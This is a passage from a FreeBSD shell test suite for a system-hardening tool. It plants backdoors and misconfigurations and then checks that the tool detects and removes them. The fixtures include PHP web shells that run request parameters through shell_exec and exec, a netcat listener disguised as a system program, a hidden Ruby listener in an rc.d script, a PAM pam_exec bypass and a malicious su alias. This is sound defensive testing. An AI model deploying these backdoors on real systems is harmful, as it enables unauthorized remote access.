  check "an account with a crontab is deleted without waiting for an answer" timeout 60 script -q /dev/null sh -c "CCP_LIB=1; . $S; TMP=/root/ltmp BK=/root/lbk MANIFEST=/root/lman REPORT=/root/lrep; delete_user old; true"; check "...really" no id old
  mkdir -p /etc/rc.conf.d; echo "pf_enable='YES'" > /etc/rc.conf.d/pf; check "a value in single quotes counts" lib rc_yes pf_enable; rm /etc/rc.conf.d/pf
}

walls() {  # firewalls that were there before, Apache with two files
  echo 'Root!Pass2026x' | pw usermod root -h 0; conf 'ssh apache'; sysrc apache24_enable=YES pf_enable=YES > /dev/null; service apache24 start > /dev/null 2>&1; kldload pf 2> /dev/null
  printf 'block in all\npass out all\npass in proto tcp to port 22\n' > /etc/pf.conf; pfctl -ef /etc/pf.conf 2> /dev/null; audit firewall; check "a closed port of a critical service is found" out 'pf does not open ports.*80/tcp'
  printf 'block in all\npass out all\npass in proto tcp to port { 22 80 443 }\n' > /etc/pf.conf; pfctl -f /etc/pf.conf 2> /dev/null; audit firewall; check "good rules of somebody else are left alone" no out '\[HIGH\]|replaced'
  echo 'pass all' > /etc/pf.conf; audit firewall; check "rules that only count after a reboot are checked too" out 'HIGH.*After a reboot pf does not block'; echo 'nonsense here' > /etc/pf.conf; audit firewall; check "...and a file that pf cannot read" out 'HIGH.*cannot read'
  printf 'pass all\n' > /usr/local/etc/pf.conf; sysrc pf_rules=/usr/local/etc/pf.conf > /dev/null; pfctl -f /usr/local/etc/pf.conf 2> /dev/null; apply firewall; check "the file that pf reads at boot is changed" grep -q '^block in log all' /usr/local/etc/pf.conf
  pfctl -d 2> /dev/null; sysrc pf_enable=NO > /dev/null; sysrc -x pf_rules; kenv net.inet.ip.fw.default_to_accept=1 > /dev/null; sysrc firewall_enable=YES firewall_type=open firewall_quiet=YES > /dev/null; service ipfw start > /dev/null 2>&1
  apply firewall; ipfw list | tail -n 3 | sed 's/^/  ipfw: /'; check "ipfw blocks" sh -c 'ipfw list | grep -E " (allow|deny) ip from any to any$" | tail -n 2 | head -n 1 | grep -q deny'; check "...but lets the critical ports in" sh -c 'ipfw list | grep -q "to me 80" && ipfw list | grep -q "to me 22"'; check "...and SSH still answers" sh -c 'nc -w 5 127.0.0.1 22 < /dev/null | grep -q SSH'
  service ipfw stop > /dev/null 2>&1; sysctl net.inet.ip.fw.enable=0 > /dev/null; sysrc firewall_enable=NO > /dev/null
  printf 'ServerTokens Full\nTraceEnable On\n<Directory "/usr/local/www/apache24/data">\n  Options All\n</Directory>\n' > /usr/local/etc/apache24/Includes/zz.conf; service apache24 restart > /dev/null 2>&1; apply apps
  check "Apache hides its version, also with two files" sh -c 'printf "HEAD / HTTP/1.0\r\n\r\n" | nc -w 3 127.0.0.1 80 | grep "^Server: Apache" | grep -qv /'; check "...and ignores TRACE" no sh -c 'printf "TRACE / HTTP/1.0\r\nX-T: 1\r\n\r\n" | nc -w 3 127.0.0.1 80 | grep "^X-T"'
  check "Options All no longer lists folders" no grep -qE 'Options All' /usr/local/etc/apache24/Includes/zz.conf; check "Apache still runs" service apache24 onestatus; check "...and FIXED is right" no out 'NOT .fully'
  sysrc nginx_enable=YES apache24_enable=NO > /dev/null; service apache24 onestop > /dev/null 2>&1; mkdir -p /usr/local/etc/nginx/sites; sed -i '' 's#^    include  *mime.types;#&\n    include /usr/local/etc/nginx/sites/*;#' /usr/local/etc/nginx/nginx.conf; printf 'server { listen 81; root /tmp; autoindex on; }\n' > /usr/local/etc/nginx/sites/intranet; service nginx start > /dev/null 2>&1
  conf 'ssh nginx'; apply apps; check "nginx: files without .conf are found" grep -q 'autoindex off' /usr/local/etc/nginx/sites/intranet; check "nginx hides its version" sh -c 'printf "HEAD / HTTP/1.0\r\n\r\n" | nc -w 3 127.0.0.1 81 | tr -d "\r" | grep -qx "Server: nginx"'
}

jails() {  # what LolMeBSD, a practice image with ezjail, showed: normal things that looked like malware, and one question per file
  conf ssh; B=/usr/jails/basejail; mkdir -p $B/usr/bin $B/bin $B/lib $B/var/empty /usr/jails/shop/usr/bin /usr/jails/shop/usr/local/bin /usr/jails/shop/basejail /usr/jails/old/usr/bin /usr/jails/old/bin
  cp /bin/freebsd-version $B/bin/; for x in su passwd login; do cp /usr/bin/$x $B/usr/bin/; chmod 4555 $B/usr/bin/$x; done; cp /lib/libc.so.7 $B/lib/; chflags schg $B/lib/libc.so.7 $B/var/empty
  cp /bin/sh $B/usr/bin/lock; chmod 4555 $B/usr/bin/lock; cp /usr/bin/id $B/usr/bin/quota; chmod 4555 $B/usr/bin/quota   # two fakes with the names of normal programs
  cp /usr/bin/id /usr/jails/shop/usr/local/bin/helper; chmod 4755 /usr/jails/shop/usr/local/bin/helper
  sed 's/^USERLAND_VERSION=.*/USERLAND_VERSION="13.0-RELEASE"/' /bin/freebsd-version > /usr/jails/old/bin/freebsd-version; cp /usr/bin/id /usr/jails/old/usr/bin/su; cp /bin/csh /usr/jails/old/usr/bin/passwd; chmod 4555 /usr/jails/old/usr/bin/su /usr/jails/old/usr/bin/passwd
  mount -t nullfs -o ro $B /usr/jails/shop/basejail
  # a folder that is open for everybody, with a file that a job uses, and one open file somewhere else
  mkdir -p /srv/share/a/b; for i in 1 2 3 4 5 6 7 8 9; do echo x > "/srv/share/a/f $i"; done; echo x > /srv/share/a/b/job.txt; chmod -R 777 /srv/share; mkdir -p /srv/share-two; echo x > /srv/share-two/one; chmod 666 /srv/share-two/one
  echo '0 3 * * * root /bin/cat /srv/share/a/b/job.txt' >> /etc/crontab
  mkdir -p /srv/many; for i in 1 2 3 4 5 6; do echo x > /srv/many/$i.txt; done; chmod 666 /srv/many/*
  apply permissions
  check "SUID programs of a jail that are FreeBSD's own are normal" no out 'basejail/usr/bin/(su|passwd|login)'; check "...also through the second mount" no out 'shop/basejail'
  check "a shell under the name of a normal program is found" out 'CRITICAL.*basejail/usr/bin/lock'; check "...and another program too" out 'CRITICAL.*basejail/usr/bin/quota'; check "...both lose the bits" find $B/usr/bin/lock $B/usr/bin/quota -perm -4000 -exec false {} +
  check "a SUID program of nobody in a jail is found" out 'CRITICAL.*shop/usr/local/bin/helper'
  check "a jail with another version is not compared" out 'INFO.*jails/old has another version'; check "...but a shell in it is found" out 'CRITICAL.*old/usr/bin/passwd'; check "...and nothing else" no out 'CRITICAL.*old/usr/bin/su'
  check "one question for a whole open folder" test "$(grep -c '^? .*all of them.* y$' "$OUT")" = 2; check "...with examples" out '/srv/share/a/f 3'; check "...it is closed" test "$(find /srv/share /srv/many -perm -0002 | wc -l | tr -d ' ')" = 0
  check "a file that a job uses has its own question" out '^\[HIGH\] Everyone can change this file: /srv/share/a/b/job.txt'; check "a single open file too" out '^\[HIGH\] Everyone can change this file: /srv/share-two/one'
  undo; check "--undo: everything is open again" test "$(find /srv/share /srv/many -perm -0002 | wc -l | tr -d ' ')" = 19
  umount /usr/jails/shop/basejail
  # sounds of the scoring program, a browser, names of the own network
  mkdir -p /opt/aeacus/assets/wav /home/bob/.config/chromium/Default/Extensions/x/1/a /home/bob/.config/chromium/ZxcvbnData/3; for f in /opt/aeacus/assets/wav/alarm.wav /home/bob/.config/chromium/Default/Extensions/x/1/a/n.webm /home/bob/.config/chromium/ZxcvbnData/3/passwords.txt /home/bob/song.mp3 /home/bob/.config/chromium/secret-passwords.txt; do echo x > "$f"; done
  apply files; check "the scoring program keeps its sounds" test -f /opt/aeacus/assets/wav/alarm.wav; check "...they are not even mentioned" no out 'alarm\.wav'; check "a song is still found" no test -f /home/bob/song.mp3
  check "files of a browser are no finding" no out 'n\.webm|ZxcvbnData'; check "...a hidden list next to them is" out 'secret-passwords'
  printf '127.0.0.1 shop.local mail.shop.local\n127.0.0.1 update.example.com\n6.6.6.6 files.local\n' >> /etc/hosts; printf 'export ENV=$HOME/.shrc\nalias su=/tmp/su\n' >> /root/.profile; printf '%s\n' "$B /usr/jails/shop/basejail nullfs ro 0 0" > /etc/fstab.shop; printf '%s\n/ /usr/jails/old/host nullfs rw 0 0\n' "$B /usr/jails/old/basejail nullfs ro 0 0" > /etc/fstab.old
  sysrc kld_list+=nosuchmodule > /dev/null
  audit backdoors; check "own names for this machine are fine" no out '[0-9]+:127.0.0.1 shop.local'; check "...a real address on it is not" out '[0-9]+:127.0.0.1 update.example.com'; check "...an own name on a foreign address is not" out '[0-9]+:6.6.6.6 files.local'
  check "FreeBSD's ENV line is fine" no out 'export ENV='; check "...an alias for su is not" out 'alias su='
  check "ezjail's fstab is fine" no out 'check it.: /etc/fstab.shop'; check "...one that shows the jail the whole disk is not" out 'check it.: /etc/fstab.old'
  check "protected files of a jail are normal" no out 'basejail/(lib/libc|var/empty)'; check "a module that does not exist is said to be missing" out 'WARN.*nosuchmodule.*no such module'
  # PAM settings that a package brings
  if pkg -N > /dev/null 2>&1; then
    mkdir -p /tmp/pk/usr/local/etc/pam.d; printf 'auth required pam_permit.so\naccount required pam_permit.so\n' > /tmp/pk/usr/local/etc/pam.d/autotest.sample
    printf 'name: ccptest\nversion: "1"\norigin: local/ccptest\ncomment: test\ndesc: test\nmaintainer: a@example.com\nwww: http://example.com\nprefix: /usr/local\n' > /tmp/pk.m; echo /usr/local/etc/pam.d/autotest.sample > /tmp/pk.l
    (cd /tmp && pkg create -M /tmp/pk.m -p /tmp/pk.l -r /tmp/pk -o /tmp) > /dev/null 2>&1; pkg add /tmp/ccptest-1.pkg > /dev/null 2>&1
    check "(plant) the package is there" pkg info -e ccptest; cp /usr/local/etc/pam.d/autotest.sample /usr/local/etc/pam.d/autotest; audit auth; check "PAM settings exactly as in the package are fine" no out 'autotest'
    echo 'auth sufficient pam_exec.so /tmp/x' >> /usr/local/etc/pam.d/autotest; audit auth; check "...changed ones are not" out 'autotest'
    echo 'auth sufficient pam_exec.so /tmp/x' >> /usr/local/etc/pam.d/autotest.sample; cp /usr/local/etc/pam.d/autotest.sample /usr/local/etc/pam.d/autotest; audit auth; check "...not even if the sample was changed too" out 'autotest'
  else echo "SKIP pkg is not installed"; fi
}

holes() {  # what the first scored run on LolMeBSD showed: each problem next to something normal that looks like it
  conf "ssh shopd jail ezjail" 'TestStrong!2026#9'; W=/usr/jails/shop/usr/local/www/data; mkdir -p /usr/jails/shop/usr/bin $W/lib
  # a critical program that runs under another path, with a foreign line in its start file
  mkdir -p /usr/local/shopd; cp /usr/bin/nc /usr/local/shopd/shopd; ln -s /usr/local/shopd/shopd /usr/local/bin/shopd
  printf '#!/bin/sh\n# PROVIDE: shopd\n# REQUIRE: NETWORKING\n. /etc/rc.subr\nname=shopd\nrcvar=shopd_enable\nload_rc_config $name\npidfile=/var/run/shopd.pid\nstart_cmd=shopd_start\nshopd_start() {\n\t/usr/sbin/daemon -p ${pidfile} /usr/local/bin/shopd -k -l 7777\n\t/usr/local/bin/ruby -rsocket -e "s=TCPServer.new(8996);loop do;c=s.accept();end" &\n}\nrun_rc_command $1\n' > /usr/local/etc/rc.d/shopd
  # netcat between the programs of FreeBSD, under a harmless name
  cp /usr/bin/nc /usr/bin/systemcaudit; printf '#!/bin/sh\n# PROVIDE: systemcaudit\n# REQUIRE: NETWORKING\n. /etc/rc.subr\nname="systemcaudit"\nrcvar="systemcaudit_enable"\nstart_cmd="${name}_start"\nsystemcaudit_start() { /usr/sbin/daemon /bin/sh -c "systemcaudit -lnv 9999 &"; }\nload_rc_config $name\nrun_rc_command "$1"\n' > /usr/local/etc/rc.d/systemcaudit
  chmod 755 /usr/local/etc/rc.d/shopd /usr/local/etc/rc.d/systemcaudit; sysrc shopd_enable=YES systemcaudit_enable=YES > /dev/null; service shopd start > /dev/null 2>&1; service systemcaudit start > /dev/null 2>&1
  # flags, also on a disk of its own
  chmod 755 /home/bob; chflags schg /home/bob; mkdir -p /mnt/x; m=$(mdconfig -a -t swap -s 20m); newfs "/dev/$m" > /dev/null; mount "/dev/$m" /mnt/x; echo x > /mnt/x/locked; chflags schg /mnt/x/locked
  # settings: log rotation that starts a program, security checks off, disks for a jail, a login class
  printf '#!/bin/sh\necho hi\n' > /usr/local/bin/mattlogger; chmod 755 /usr/local/bin/mattlogger; printf '/var/log/logger.log\troot:wheel\t644  3\t   10   *     JCR  /usr/local/bin/mattlogger\n/var/log/fine.log\t644  3\t10   *     JR   /usr/bin/true\n' >> /etc/newsyslog.conf
  sed -i '' -e 's/^daily_output="root"/daily_output="bob"/' -e 's/^security_status_passwdless_enable="YES"/security_status_passwdless_enable="NO"/' /etc/defaults/periodic.conf; echo 'newer_version_enable="NO"' >> /etc/defaults/devd.conf
  printf 'security_status_pkgaudit_enable="NO"\ndaily_output="/var/log/daily.log"\ndaily_clean_disks_enable="NO"\n' > /etc/periodic.conf
  printf "[devfsrules_jail_meow=10]\nadd include \$devfsrules_jail\nadd path 'ada*' unhide\nadd path 'kmem' unhide\nadd path 'pts/*' unhide\n" > /etc/devfs.rules
  printf 'vip:\\\n\t:times.allow=Al0500-0700:\\\n\t:tc=default:\n' >> /etc/login.conf; sed -i '' 's/passwd_format=sha512/passwd_format=md5/' /etc/login.conf; cap_mkdb /etc/login.conf; pw usermod bob -L vip; pw groupmod operator -m bob
  # web shells in a jail
  { echo '<?php'; for f in exec shell_exec system passthru popen proc_open; do echo "function r_$f(\$cmd) { if (function_exists('$f')) { \$o = $f(\$cmd); return \$o; } }"; done; i=0; while [ $i -lt 90 ]; do i=$((i + 1)); echo "// some text that makes the page as long as a real one, line $i"; done; echo 'if (isset($_GET["feature"])) { $cmd = $_POST["cmd"]; echo json_encode(r_exec($cmd)); } ?>'; } > $W/tool.php
  { printf '<?php\nPhar::mapPhar("tool.phar");\n__HALT_COMPILER(); ?>\n'; cat $W/tool.php; } > $W/lib/packed.phar   # a packed program: PHP stops at that line
  printf '<?php\n$cmd = $_REQUEST["c"];\n$out = shell_exec($cmd);\necho $out;\n' > $W/small.php; echo '<?php echo htmlspecialchars($_GET["q"]); $db->exec("DELETE FROM t WHERE id=" . (int) $_POST["id"]);' > $W/lib/form.php; echo '<?php echo exec("uptime"); ?>' > $W/lib/uptime.php
  # a jail that somebody else than "jail" starts, with a syslogd of its own; the one of this machine is off
  printf '#!/bin/sh\n# PROVIDE: ezjail\n. /etc/rc.subr\nname=ezjail\nrcvar=ezjail_enable\nload_rc_config $name\nstart_cmd=:\nstop_cmd=:\nstatus_cmd=false\nrun_rc_command $1\n' > /usr/local/etc/rc.d/ezjail; chmod 755 /usr/local/etc/rc.d/ezjail; sysrc ezjail_enable=YES syslogd_enable=NO > /dev/null; service syslogd onestop > /dev/null 2>&1
  jail -c name=t1 path=/ ip4=inherit ip6=inherit persist > /dev/null; jexec t1 /usr/sbin/syslogd -P /var/run/s1.pid > /dev/null 2>&1; sleep 1
  check "(plant) the own program and netcat listen" sh -c 'sockstat -4l | grep -q ":7777" && sockstat -4l | grep -q ":9999"'; check "(plant) a syslogd in the jail listens" sh -c 'sockstat -4l | grep -q "syslogd.*:514"'
  cp /etc/newsyslog.conf /root/nsl.old; cp /usr/local/etc/rc.d/shopd /root/shopd.old
  apply users,auth,permissions,services,backdoors
  check "the critical program still runs" sh -c 'sockstat -4l | grep -q ":7777"'; check "...nobody is asked whether to kill it" no out '^\? Kill process .*shopd|no package listens.*shopd'; check "...it is named as kept" out 'INFO.*Kept.*shopd'
  check "the foreign line in its start file is found" out 'TCPServer'; check "...and off" sh -c 'grep -q "^# DISABLED-BY-CCP:.*TCPServer" /usr/local/etc/rc.d/shopd'; check "...the rest of it works" sh -c 'sh -n /usr/local/etc/rc.d/shopd && grep -q "^.*daemon -p" /usr/local/etc/rc.d/shopd'
  check "netcat under another name is found" out 'CRITICAL.*a copy of /usr/bin/nc.*systemcaudit|CRITICAL.*systemcaudit.*a copy of /usr/bin/nc'; check "...stopped" no sh -c 'sockstat -4l | grep -q ":9999"'; check "...deleted, with its start file" no sh -c 'ls /usr/bin/systemcaudit || ls /usr/local/etc/rc.d/systemcaudit'
  check "no program of FreeBSD is called foreign" test "$(grep -c 'lies in a folder of FreeBSD' "$OUT")" -le 1; grep 'lies in a folder of FreeBSD' "$OUT" | grep -v systemcaudit; check "...netcat itself stays" test -x /usr/bin/nc
  check "a locked home folder is closed" test "$(stat -f %Lp /home/bob)" = 750; check "a locked file on another disk is found and free" sh -c '[ -z "$(find /mnt/x -flags +schg)" ]'
  check "the log rotation starts no foreign program" no grep -qE '^[^#].*mattlogger' /etc/newsyslog.conf; check "...a program of FreeBSD stays" grep -q '^/var/log/fine.log' /etc/newsyslog.conf
  check "FreeBSD's own defaults are back" cmp -s /etc/defaults/periodic.conf /var/db/etcupdate/current/etc/defaults/periodic.conf; check "...not for a file that could be from another version" grep -q newer_version /etc/defaults/devd.conf
  check "security checks run again" no grep -q '^security_status_pkgaudit' /etc/periodic.conf; check "...other settings stay" test "$(grep -c '^daily_' /etc/periodic.conf)" = 2
  check "the jail does not see disks and memory" no grep -qE "^add path '(ada|kmem)" /etc/devfs.rules; check "...but its terminals" grep -q "^add path 'pts" /etc/devfs.rules
  check "the ordinary login class" test -z "$(pw usershow bob | cut -d: -f5 | grep -v default)"; check "new password: a strong hash although login.conf said MD5" sh -c 'grep "^bob:" /etc/master.passwd | grep -qF ":\$6\$"'
  h=$(grep '^bob:' /etc/master.passwd | cut -d: -f2); check "...and it is the right password" test "$(printf '%s\n' 'TestStrong!2026#9' | openssl passwd -6 -salt "$(echo "$h" | cut -d'$' -f3)" -stdin)" = "$h"
  check "web shells in the jail are gone" no sh -c "ls $W/tool.php || ls $W/small.php"; check "...normal pages are not" ls $W/lib/form.php $W/lib/uptime.php $W/lib/packed.phar; check "...or named" no out 'web shell.*(form|uptime|packed)'
  check "ezjail runs" no out '(WARN|\?).*ezjail'; check "...and is said to start the jails" out 'INFO.*jails are started by ezjail'; check "the syslogd of a jail is not this machine's" no out 'accepts log messages from the network'
  check "nothing went wrong" no out 'NOT \(fully\)'; grep 'NOT (fully)' "$OUT"
  # the question about a group shows what the README says about the group, not only about the person
  printf 'Authorized Users (all operators):\nbob\n' > /root/r.txt; pw groupmod operator -m bob; ( CCP_LIB=1; . "$S"; TMP=/root/ltmp2; mkdir -p $TMP; cp /root/r.txt $TMP/readme; readme_says operator operators ) > "$OUT" 2>&1; check "the README's sentence about a group is found" out 'all operators'
  chflags noschg /home/bob 2>/dev/null; undo; check "--undo: the settings are back" sh -c 'cmp -s /etc/newsyslog.conf /root/nsl.old && cmp -s /usr/local/etc/rc.d/shopd /root/shopd.old && grep -q "^security_status_pkgaudit" /etc/periodic.conf && test -x /usr/bin/systemcaudit'; check "...the pages too" ls $W/tool.php $W/small.php
  jail -r t1; umount /mnt/x
}

setup
# shellcheck disable=SC2048
for g in ${*:-users auth permissions firewall ssh services kernel backdoors files packages safety review review2 review3 apps needs yesall lists corners proof walls jails holes}; do echo "== $g"; $g; done
echo "FreeBSD $(freebsd-version): $P passed, $F failed"
[ $F -eq 0 ]
